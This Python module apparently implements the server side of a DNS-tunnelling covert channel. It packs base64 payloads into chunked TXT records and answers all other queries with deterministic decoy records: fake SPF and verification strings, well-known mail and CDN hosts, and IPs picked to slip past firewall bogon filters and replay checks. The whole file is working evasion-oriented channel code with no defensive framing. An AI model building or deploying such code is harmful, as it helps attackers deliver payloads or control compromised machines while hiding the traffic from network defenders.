import base64, random
from dnslib import DNSRecord, RR, QTYPE, A, AAAA, CNAME, MX, TXT

# FNV-1a 32-bit — chosen because it's fast, stateless, and gives decent
# distribution across the IP/TTL space without needing hashlib
_FNV_OFFSET = 2166136261
_FNV_PRIME = 16777619
_MOD32 = 0x100000000

# first octets that won't upset bogon filters on any sane NGFW
_SAFE_FIRST = (20, 23, 35, 52, 54, 104, 142)
_SAFE_LEN = 7

_EMPTY_TXT_VALUES = (
    "v=spf1 include:_spf.google.com ~all",
    "google-site-verification=abc123",
    "MS=ms12345678",
)
_MX_HOSTS = (
    "mail.google.com.",
    "smtp.outlook.com.",
    "mx1.emailsrvr.com.",
    "aspmx.l.google.com.",
    "mail.protonmail.ch.",
)
_CNAME_TARGETS = (
    "cdn.cloudflare.net.",
    "ghs.googlehosted.com.",
    "d1234abcd.cloudfront.net.",
    "lb.wordpress.com.",
)


def _fnv1a(domain):
    h = _FNV_OFFSET
    for ch in domain:
        h = ((h ^ ord(ch)) * _FNV_PRIME) % _MOD32
    return h


def _det_ip(domain):
    h = _fnv1a(domain)
    # byte4 clamped to 1-254 so we never land on network or broadcast addr
    return (
        f"{_SAFE_FIRST[(h >> 24) % _SAFE_LEN]}."
        f"{(h >> 16) & 0xFF}.{(h >> 8) & 0xFF}.{(h % 254) + 1}"
    )


def _det_ipv6(ipv4):
    # IPv4-mapped IPv6 in hex form — dnslib chokes on dotted-decimal inside ::ffff:
    a, b, c, d = ipv4.split(".")
    return f"::ffff:{int(a):02x}{int(b):02x}:{int(c):02x}{int(d):02x}"


def dns_data_response(dns_request, payload_bytes):
    """Pack payload into TXT RRs. One RR per 255-char b64 chunk (DNS char-string limit)."""
    b64_data = base64.b64encode(payload_bytes).decode("ascii")

    reply = dns_request.reply()
    qname = dns_request.q.qname
    ttl = random.randint(60, 300)

    parts = [b64_data[i : i + 255] for i in range(0, len(b64_data), 255)]
    for part in parts:
        reply.add_answer(RR(qname, QTYPE.TXT, ttl=ttl, rdata=TXT(part)))

    return reply.pack()


def dns_empty_response(dns_request):
    """Deterministic empty response — same query always gets same answer, survives replay checks."""
    domain = str(dns_request.q.qname).rstrip(".")
    h = _fnv1a(domain)
    ttl = 60 + (h % 241)

    reply = dns_request.reply()
    qname = dns_request.q.qname
    qtype = QTYPE[dns_request.q.qtype]
    ipv4 = _det_ip(domain)

    if qtype == "TXT":
        reply.add_answer(
            RR(
                qname,
                QTYPE.TXT,
                ttl=ttl,
                rdata=TXT(_EMPTY_TXT_VALUES[h % len(_EMPTY_TXT_VALUES)]),
            )
        )
    elif qtype == "A":
        reply.add_answer(RR(qname, QTYPE.A, ttl=ttl, rdata=A(ipv4)))
    elif qtype == "AAAA":
        reply.add_answer(RR(qname, QTYPE.AAAA, ttl=ttl, rdata=AAAA(_det_ipv6(ipv4))))
    elif qtype == "CNAME":
        reply.add_answer(
            RR(
                qname,
                QTYPE.CNAME,
                ttl=ttl,
                rdata=CNAME(_CNAME_TARGETS[h % len(_CNAME_TARGETS)]),
            )
        )
    elif qtype == "MX":
        reply.add_answer(
            RR(qname, QTYPE.MX, ttl=ttl, rdata=MX(_MX_HOSTS[h % len(_MX_HOSTS)]))
        )
    else:
        reply.add_answer(RR(qname, QTYPE.A, ttl=ttl, rdata=A(ipv4)))

    return reply.pack()
